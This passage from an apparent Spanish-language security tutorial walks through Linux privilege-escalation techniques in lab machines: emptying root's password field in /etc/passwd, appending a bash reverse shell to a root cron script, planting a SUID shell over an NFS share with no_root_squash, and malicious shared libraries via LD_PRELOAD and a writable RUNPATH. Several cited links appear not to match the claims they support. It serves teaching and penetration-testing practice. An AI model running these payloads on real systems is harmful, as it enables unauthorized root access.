El valor `x` indica que la contraseña está establecida y almacenada en `/etc/shadow`. Usamos Python para eliminar precisamente la `x`, dejando la contraseña vacía:

```bash
buda@f9d98d1245a5:~$ /usr/bin/python3.12 -c "import re; data = open('/etc/passwd').read(); open('/etc/passwd', 'w').write(re.sub(r'^root:x:', 'root::', data))"
```

Verificamos el resultado:

```bash
buda@f9d98d1245a5:~$ cat /etc/passwd | grep "root"
root::0:0:root:/root:/bin/bash
```

El campo de contraseña ahora está vacío (`::`), lo que significa que root ya no tiene contraseña. Finalmente ejecutamos:

```bash
su root
```

Y obtenemos acceso root sin necesidad de contraseña.

<img src="/budahacksecurity/uploads/md_images/privL/privL14.png" style="max-width:100%; border-radius:8px;">



##### Escalada de Privilegios vía Cron Job

**¿Qué son los Cron Jobs?**

Los cron jobs son tareas programadas que se ejecutan automáticamente sin requerir intervención del usuario. Estas tareas pueden ejecutarse con los privilegios de `root` o de cualquier otro usuario del sistema. El comando `crontab` se usa para crear y gestionar estas tareas, y los archivos generados son ejecutados por el daemon `cron` según el horario definido.

Cuando se crea un cron job, se almacena en:

```bash
/var/spool/cron
```

correspondiente al usuario que lo creó.

**Formato de los Cron Jobs**

Es importante distinguir entre dos formatos:

**Crontab de usuario** (6 campos):

```
minute hour day_of_month month day_of_week command
```

**`/etc/crontab` del sistema** (7 campos — incluye el campo de usuario):

```
minute hour day_of_month month day_of_week user command
```

Ejemplo:

```bash
0 */10 * * * /home/buda/backup.sh
```

Esto ejecuta el script a las 00:00, 10:00 y 20:00 todos los días.
##### Analogía

Siguiendo la analogía del castillo:

- El sistema operativo es el **castillo** 
- `root` es el **rey**
- Los programas son **sirvientes**
- Los cron jobs son **órdenes automáticas**

Un cron job es como una orden que el rey deja programada para que un sirviente la ejecute en un momento específico. Por ejemplo:

- _"Todos los días a las 12, limpia el patio"_
- _"Cada 5 minutos, revisa la puerta"_

Estas órdenes se ejecutan automáticamente, sin que nadie las active manualmente.

**¿Cómo Pueden los Cron Jobs Llevar a la Escalada de Privilegios?** 

Algunas aplicaciones crean tareas programadas dentro de `/etc/cron.d`. Si estas tareas están mal configuradas, pueden permitir la escalada de privilegios.

Consideremos el siguiente script:

```bash
#!/usr/bin/bash
echo "Cleanup executed on $(date)" >> /var/log/cleanup.log
```

El problema de seguridad aparece cuando los permisos del script están mal configurados. Por ejemplo, si se asignan permisos `777`:

```bash
chmod 777 script.sh
```

Esto significa que **cualquier usuario del sistema** tiene permisos de lectura, escritura y ejecución sobre el archivo. Si este script es ejecutado por un cron job definido en `/etc/cron.d` corriendo como **root**, un atacante podría modificar su contenido para incluir comandos maliciosos — que también se ejecutarán como root.

Además, incluso si el archivo no tiene permisos `777`, si el usuario comprometido pertenece a un grupo que tiene permisos de escritura sobre el script, aún podría modificarlo y aprovechar la ejecución automática para escalar privilegios.

> Para una explicación más detallada sobre la configuración de cron jobs, recomiendo: [Cron Jobs Guide — Cronitor](https://cronitor.io/guides/cron-jobs)



Enumeración

**A. Inspección Manual de `/etc/crontab`**

El primer paso es revisar el archivo de configuración del sistema. A diferencia de los crontabs de usuario, este archivo puede ser leído por todos los usuarios y define tareas globales.

```bash
cat /etc/crontab

# m h dom mon dow user command
* * * * * root /opt/scripts/clean.sh
```

Observamos que `/opt/scripts/clean.sh` es ejecutado por **root** cada minuto (`* * * * *`). Esta es una señal crítica de una posible vulnerabilidad.

---

**B. Análisis de Permisos**

Al buscar archivos escribibles por cualquier usuario con:

```bash
find / -path /proc -prune -o -type f -perm -o+w 2>/dev/null
```

Es posible que el script `/opt/scripts/clean.sh` **no aparezca**. Esto sucede porque en muchas configuraciones, los permisos de escritura están restringidos al **grupo** y no a otros. Si el archivo tiene permisos `-rwxrwxr--` y tu usuario pertenece al grupo `buda`, tienes acceso de escritura — pero el comando anterior no lo detectará porque el bit de escritura de `Others` está desactivado. En su lugar, usa:

```bash
find / -path /proc -prune -o -type f -writable 2>/dev/null
```

---

**C. Directorios Cron del Sistema**

No todas las tareas están en el archivo principal. Linux usa directorios para organizar ejecuciones automáticas:

```bash
ls -la /etc/cron.*
```

- `/etc/cron.d/` — Configuraciones específicas de aplicaciones
- `/etc/cron.daily/` `/etc/cron.hourly/` `/etc/cron.weekly/` `/etc/cron.monthly/` — Scripts ejecutados en intervalos fijos. Si puedes escribir en alguno de estos scripts o directorios, puedes ejecutar código como root cuando se cumpla el ciclo.

---

**D. Enumeración Dinámica con `pspy64`**

A veces los administradores crean tareas programadas en el crontab privado de root (`/var/spool/cron/crontabs/root`), que no puede ser leído por usuarios normales. Aquí es donde entra **pspy64** — nos permite monitorear procesos en tiempo real sin necesitar privilegios de root, y es capaz de capturar procesos que se ejecutan por periodos muy cortos, como los cron jobs.

```bash
./pspy64 -pf -i 1000
```

Esto nos permite ver el comando exacto que se está ejecutando, el **UID** (buscamos `UID=0`), y si el proceso interactúa con archivos que podemos controlar. Si ves un proceso de root apareciendo cada 60 segundos, has confirmado un cron job activo.

```
2026/04/25 08:50:01 FS:                 OPEN | /opt/scripts/clean.sh
2026/04/25 08:50:01 FS:               ACCESS | /opt/scripts/clean.sh
2026/04/25 08:50:01 FS:        CLOSE_NOWRITE | /opt/scripts/clean.sh
```

La herramienta ha capturado actividad del sistema de archivos en tiempo real:

1. **OPEN / ACCESS** — El sistema (Cron) abre y accede a `/opt/scripts/clean.sh` exactamente a las `08:50:01`, coincidiendo con el inicio de un nuevo minuto.
2. **CLOSE_NOWRITE** — El archivo se cierra después de ser leído. El flag `NOWRITE` es esperado, ya que el motor de cron solo necesita leer las instrucciones del script para ejecutarlas.

**Explotación**

Una vez confirmada la ejecución periódica de root vía `pspy64` y verificados los permisos de escritura para el grupo `buda`, procedemos a inyectar el payload.

**Verificar Permisos**

Confirmamos que aunque el archivo pertenece a root, el grupo `buda` (al cual pertenecemos) tiene permisos completos (`rwx`):

```bash
buda@c3b1a69320eb:~$ ls -la /opt/scripts/clean.sh
-rwxrwxr-- 1 root buda 79 Apr 25 08:12 /opt/scripts/clean.sh
```

**Inyección del Payload**

Usamos el operador de redirección `>>` para agregar nuestro payload al final del script sin destruir su contenido original. Inyectamos una reverse shell de Bash:

```bash
echo -n "bash -i >& /dev/tcp/172.17.0.1/1234 0>&1" >> /opt/scripts/clean.sh
```

Configuramos un listener y esperamos a que se ejecute el cron job — obteniendo una shell root dentro del siguiente minuto.

<img src="/budahacksecurity/uploads/md_images/privL/privL15.png" style="max-width:100%; border-radius:8px;">


> Esta vulnerabilidad también puede abusarse mediante PATH hijacking o directorios escribibles, dependiendo de cómo esté implementado el cron job.


#### Técnicas Varias

**Permisos Débiles en NFS**
NFS (Network File System) permite compartir archivos y directorios a través de la red entre sistemas Unix/Linux. Una configuración insegura — como exports con permisos excesivos o la opción `no_root_squash` — puede permitir que un atacante obtenga acceso no autorizado o escale privilegios en el servidor.

**Por qué `no_root_squash` es peligroso:**

Por defecto, la opción `root_squash` evita que los usuarios root en las máquinas cliente tengan privilegios de root en el servidor NFS — cualquier solicitud proveniente del UID 0 en el cliente se mapea al usuario `nobody` en el servidor. La opción `no_root_squash` deshabilita esta protección, permitiendo que los usuarios root del cliente conserven privilegios root completos al acceder al recurso NFS compartido.

Además, NFS confía en el UID y GID indicados por el cliente que se conecta para controlar el acceso a archivos (cuando no se usa Kerberos). Esto significa que si la máquina atacante configura su UID como 0 (root), el servidor NFS lo respetará.


**1. Enumeración**

**Enumeración Remota (desde la máquina atacante)**

Listar todos los mounts accesibles en el objetivo:

```
showmount -e 192.168.0.8
Export list for 192.168.0.8:
/var/nfs/backup *
```

 **Enumeración Local (desde una shell con bajos privilegios en la víctima)**

Si ya estamos en el objetivo con un usuario limitado, leemos la configuración de exports de NFS:

```

bash-5.3$ cat /etc/exports 
# /etc/exports: the access control list for filesystems which may be exported
#		to NFS clients.  See exports(5).
#
# Example for NFSv2 and NFSv3:
# /srv/homes       hostname1(rw,sync,no_subtree_check) hostname2(ro,sync,no_subtree_check)
#
# Example for NFSv4:
# /srv/nfs4        gss/krb5i(rw,sync,fsid=0,crossmnt,no_subtree_check)
# /srv/nfs4/homes  gss/krb5i(rw,sync,no_subtree_check)
#

/var/nfs/backup *(rw,sync,no_subtree_check,no_root_squash)

```

Cualquiera de los dos métodos confirma que `no_root_squash` está activo en este recurso compartido.

**Desglose de las opciones de export:**

| Opción             | Significado                                                   |
| ------------------ | --------------------------------------------------------- |
| `rw`               | Permite acceso de lectura y escritura                             |
| `sync`             | Los datos se escriben a disco antes de que el servidor responda         |
| `no_subtree_check` | Deshabilita la verificación de subárboles (evita errores con archivos abiertos) |
| `no_root_squash`   |  Root en el cliente conserva privilegios root en el servidor   |

**Montar el Recurso Compartido (Máquina Atacante)**

Crear un punto de montaje local y montar el recurso NFS del objetivo:
```
sudo mkdir /mnt/nfs
sudo mount -t nfs 192.168.56.20:/var/nfs/general /mnt/nfs
```

Verificar el montaje:
```
mount | grep nfs
```

<img src="/budahacksecurity/uploads/md_images/privL/privL25.png" style="max-width:100%; border-radius:8px;">



**Crear y Desplegar el Binario SUID**

**Escribir el payload en C**

En la máquina atacante, crea el siguiente archivo fuente en C:
```
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main()
{
    setuid(0);
    setgid(0);
    system("/bin/bash");
    return 0;
}
```
> `#include <sys/types.h>` es necesario para las definiciones de tipo de `setuid()`/`setgid()` en algunas distribuciones.


Compilar
```
gcc shell.c -o shell
```

<img src="/budahacksecurity/uploads/md_images/privL/privL26.png" style="max-width:100%; border-radius:8px;">


Copiar al NFS 

```
cp shell /mnt/nfs/
```

Dado que `no_root_squash` está activo, el servidor NFS acepta estas operaciones desde nuestro cliente root:

```
sudo chown root:root /mnt/nfs/shell
sudo chmod 4755 /mnt/nfs/shell
```

Verificar

```
ls -la /mnt/nfs/shell
```

<img src="/budahacksecurity/uploads/md_images/privL/privL27.png" style="max-width:100%; border-radius:8px;">


**Salida esperada:**

```
-rwsr-xr-x 1 root root 16472 Jun 11 10:00 /mnt/nfs/shell
```

La `s` en `rws` confirma que el bit SUID está activo.

**Ejecutar desde la Víctima (Sesión con Bajos Privilegios)**

Desde la shell de bajos privilegios ya obtenida en la máquina víctima, navegamos hacia el directorio compartido y ejecutamos el binario:

<img src="/budahacksecurity/uploads/md_images/privL/privL28.png" style="max-width:100%; border-radius:8px;">



## Bibliotecas Compartidas y `LD_PRELOAD`

En sistemas Linux, muchos programas usan bibliotecas compartidas (archivos `.so` — Shared Objects) para acceder a funciones comunes sin incluir todo el código dentro del propio ejecutable. Esto permite que múltiples programas reutilicen el mismo código, reduciendo el tamaño del ejecutable y optimizando el uso de memoria del sistema.

**¿Qué es `LD_PRELOAD`?**

`LD_PRELOAD` es una variable de entorno usada por el enlazador dinámico de Linux (`ld.so`) para cargar una biblioteca compartida **antes** que todas las demás bibliotecas estándar del sistema — incluyendo `libc`. Su función principal es permitir la sustitución o interceptación de funciones usadas por una aplicación en tiempo de ejecución.


**`LD_PRELOAD` y la Escalada de Privilegios**

 Prerrequisitos para Este Ataque

Por defecto, `sudo` ejecuta programas en un entorno nuevo y mínimo (`env_reset`). La opción `env_keep` puede usarse para preservar ciertas variables de entorno del entorno del usuario. [GitHub](https://github.com/OWASP/CheatSheetSeries/blob/master/cheatsheets/Docker_Security_Cheat_Sheet.md)

La escalada de privilegios puede ocurrir si tienes la capacidad de ejecutar comandos con `sudo` y la salida de `sudo -l` incluye la declaración `env_keep+=LD_PRELOAD`. Esta configuración permite que la variable de entorno `LD_PRELOAD` persista y sea reconocida incluso cuando los comandos se ejecutan con `sudo`, lo que potencialmente puede llevar a la ejecución de código arbitrario con privilegios elevados. [Elastic](https://www.elastic.co/docs/reference/security/prebuilt-rules/rules/linux/privilege_escalation_writable_docker_socket)

**Ambas condiciones deben cumplirse simultáneamente:**

1. `env_keep+=LD_PRELOAD` aparece en la salida de `sudo -l`
2. El usuario puede ejecutar al menos un binario vía `sudo`


```
sudo -l 

Matching Defaults entries for vuln on debian:
    env_reset, secure_path=/usr/local/sbin\:/usr/local/bin\:/usr/sbin\:/usr/bin\:/sbin\:/bin, use_pty,
    env_keep+=LD_PRELOAD

User vuln may run the following commands on debian:
    (root) NOPASSWD: /usr/bin/find
```

- `env_keep+=LD_PRELOAD` — la variable sobrevive al reinicio del entorno de `sudo` 
- `(root) NOPASSWD: /usr/bin/find` — el usuario puede ejecutar `find` como root sin contraseña 
- Las técnicas de GTFOBins para `find` no son aplicables en esta configuración — pero `LD_PRELOAD` nos da un camino directo a root sin importar qué binario esté permitido.

**Escribir la Biblioteca Compartida Maliciosa

Crea el siguiente archivo fuente en C. La función `_init()` es llamada automáticamente por el enlazador dinámico en el momento en que la biblioteca compartida se carga en memoria:**

```
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>
#include <unistd.h>

void _init() {
unsetenv("LD_PRELOAD");
setgid(0);
setuid(0);
system("/bin/bash");
}
```

**Explicación del código:**

|Línea|Propósito|
|---|---|
|`unsetenv("LD_PRELOAD")`|Elimina la variable de inmediato para evitar que la biblioteca se cargue de nuevo recursivamente|
|`setgid(0)` / `setuid(0)`|Establece tanto el GID/UID real como el efectivo en root (0)|
|`system("/bin/bash")`|Genera una shell bash interactiva que hereda los privilegios elevados|

**Compilar el Shared Object**

```
gcc -fPIC -shared -o shell.so shell.c -nostartfiles
```

**Desglose de los flags del compilador:**

| Flag            | Propósito                                                                                                 |
| --------------- | ------------------------------------------------------------------------------------------------------- |
| `-fPIC`         | Position Independent Code — requerido para bibliotecas compartidas; permite que el código corra en cualquier dirección de memoria |
| `-shared`       | Le indica a gcc que produzca un shared object (`.so`) en lugar de un ejecutable                                   |
| `-o shell.so`   | Nombra el archivo de salida                                                                                   |
| `-nostartfiles` | Omite el enlazado de los archivos de arranque estándar del runtime de C (no necesarios ya que usamos `_init()` directamente)             |

**Ejecutar el Exploit**

Invocar el binario sudo permitido mientras inyectamos nuestra biblioteca maliciosa vía `LD_PRELOAD`:
```
sudo LD_PRELOAD=/home/buda/shell.so /usr/bin/find
```

<img src="/budahacksecurity/uploads/md_images/privL/privL29.png" style="max-width:100%; border-radius:8px;">


**Qué sucede durante la ejecución:**

1. `sudo` lanza `/usr/bin/find` como root
2. Debido a `env_keep+=LD_PRELOAD`, la variable sobrevive al reinicio del entorno
3. El enlazador dinámico carga `shell.so` **antes** que cualquier otra biblioteca
4. `_init()` se dispara de inmediato — se establecen el UID/GID de root, se lanza bash
5. `find` nunca llega a ejecutarse realmente

## Shared Object Hijacking

**¿Qué es Shared Object Hijacking?**

Shared Object Hijacking (también conocido como Shared Library Hijacking) es una técnica de escalada de privilegios que explota una configuración insegura en la forma en que las bibliotecas compartidas (archivos `.so`) son cargadas por aplicaciones Linux.

Cuando un programa necesita una función externa, el cargador dinámico (`ld.so`) busca la biblioteca correspondiente en las rutas configuradas por el sistema. Si un atacante puede controlar alguna de estas ubicaciones, puede reemplazar la biblioteca legítima con una maliciosa que se ejecutará con los privilegios del programa vulnerable.

Esta mala configuración es especialmente peligrosa cuando afecta a binarios con permisos SUID, ya que el código en la biblioteca maliciosa se ejecutará con los privilegios del propietario del binario.

##### Bibliotecas Compartidas

Las bibliotecas compartidas permiten la reutilización de código entre múltiples aplicaciones. Las ubicaciones más comunes son:

```
/lib
/usr/lib
/usr/local/lib
```

Usan la extensión `.so` (Shared Object). Ejemplos comunes:

```
libc.so.6
libpthread.so.0
libssl.so
```

##### Orden de Búsqueda de Bibliotecas

El enlazador dinámico busca bibliotecas en el siguiente orden: el valor de `DT_RUNPATH` o `DT_RPATH` (establecido con la opción del compilador `-rpath`), los directorios por defecto del sistema `/lib` y `/usr/lib`, y los directorios especificados en `/etc/ld.so.conf`. [GitHub](https://github.com/b4rdia/HackTricks/blob/master/linux-hardening/privilege-escalation/docker-breakout/abusing-docker-socket-for-privilege-escalation.md)

**RUNPATH** define directorios adicionales donde el enlazador dinámico buscará bibliotecas compartidas. Si este directorio es escribible por usuarios sin privilegios, se convierte en un vector de escalada.

Inspecciona el RUNPATH con:

```bash
readelf -d binary | grep PATH
```

Salida de ejemplo:

```
0x000000000000001d (RUNPATH)    Library runpath: [/opt/inventory]
```


##### Enumeración

**Encontrar Binarios SUID**

```bash
find / -perm -4000 -type f 2>/dev/null
```

Se encuentra un binario inusual:

```
/usr/local/bin/inventory
```

**Analizar Dependencias con `ldd`**

```bash
ldd /usr/local/bin/inventory
```

```
linux-vdso.so.1 (0x00007f3b8b8c0000)
libinventory.so => /opt/inventory/libinventory.so (0x00007f3b8b8ae000)
libc.so.6 => /usr/lib/x86_64-linux-gnu/libc.so.6 (0x00007f3b8b6a2000)
/lib64/ld-linux-x86-64.so.2 (0x00007f3b8b8c2000)
```

`libinventory.so` es una biblioteca no estándar cargada desde una ruta personalizada — esto es sospechoso.

#### Verificar el RUNPATH

```bash
readelf -d /usr/local/bin/inventory | grep PATH
```

```
0x000000000000001d (RUNPATH)    Library runpath: [/opt/inventory]
```

#### Verificar los Permisos del Directorio

```bash
ls -ld /opt/inventory
```

```
drwxrwxrwx 2 root root 4096 Jun  9 08:51 /opt/inventory
```

Escribible por cualquier usuario (`rwxrwxrwx`) — cualquier usuario puede escribir archivos aquí. El vector de ataque queda confirmado.

##### Identificar la Función Objetivo

Necesitamos conocer el nombre exacto de la función exportada por `libinventory.so` para que nuestra biblioteca maliciosa pueda reemplazarla. Tres métodos:

**Método A — `strings`**

```bash
strings /usr/local/bin/inventory
```

Al analizar la salida se revela un nombre de función: `getInventory`

**Método B — `nm` (si la biblioteca original es accesible)**

```bash
nm -D /opt/inventory/libinventory.so
```

```
                 w __cxa_finalize@GLIBC_2.2.5
0000000000001109 T getInventory
                 w __gmon_start__
                 w _ITM_deregisterTMCloneTable
                 w _ITM_registerTMCloneTable
                 U puts@GLIBC_2.2.5
```

El flag `T` significa que el símbolo está definido y exportado desde la sección `.text` (código) de la biblioteca — confirmando que `getInventory` es la función que necesitamos implementar.

**Método C — Truco del Error de Símbolo (el más confiable)**

Reemplaza temporalmente la biblioteca con una que exista pero no contenga la función requerida, forzando al binario a revelar el nombre del símbolo faltante:


```bash
cp /lib/x86_64-linux-gnu/libc.so.6 /opt/inventory/libinventory.so
/usr/local/bin/inventory
```

```
/usr/local/bin/inventory: symbol lookup error: /usr/local/bin/inventory: undefined symbol: getInventory
```

El error revela directamente el nombre de la función: `getInventory`.

**Método D — `strace` (alternativo)**

```bash
strace /usr/local/bin/inventory 2>&1 | grep -iE "open|access|no such file"
```

`strace` muestra todas las llamadas al sistema que hace el binario, incluyendo operaciones de archivos, permitiendo identificar qué shared objects intenta cargar y desde qué rutas. [GitHub](https://github.com/ivanversluis/pentest-hacktricks/blob/master/linux-unix/privilege-escalation/docker-breakout.md)

##### Crear la Biblioteca Maliciosa

Una vez que conocemos la función objetivo, escribimos un archivo en C implementándola con nuestro payload malicioso:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

void getInventory() {
    printf("Malicious library loaded\n");
    setgid(0);
    setuid(0);
    system("/bin/bash -p");
}
```

**Explicación del código:**

|Línea|Propósito|
|---|---|
|`void getInventory()`|Debe coincidir exactamente con el nombre de la función exportada — de lo contrario el binario rechaza la biblioteca|
|`setgid(0)` / `setuid(0)`|Establece tanto el GID como el UID en root (0)|
|`system("/bin/bash -p")`|Genera bash con el flag `-p`, que preserva el UID efectivo establecido por el SUID|


##### Compilar y Desplegar

Compilar la biblioteca maliciosa directamente dentro del directorio RUNPATH:

```bash
gcc mal.c -fPIC -shared -o /opt/inventory/libinventory.so
```

**Desglose de los flags del compilador:**

|Flag|Propósito|
|---|---|
|`-fPIC`|Position Independent Code — requerido para que las bibliotecas compartidas corran en cualquier dirección de memoria|
|`-shared`|Produce un shared object (`.so`) en lugar de un ejecutable|
|`-o /opt/inventory/libinventory.so`|Escribe directamente en el directorio RUNPATH, sobrescribiendo el original|

##### Ejecutar y Verificar


```bash
/usr/local/bin/inventory
```

**Salida esperada:**

```
Malicious library loaded
```

Inmediatamente seguida de una shell root. Verificar:

```bash
whoami
# root

id
# uid=0(root) gid=0(root) groups=0(root)
```

<img src="/budahacksecurity/uploads/md_images/privL/privL30.png" style="max-width:100%; border-radius:8px;">
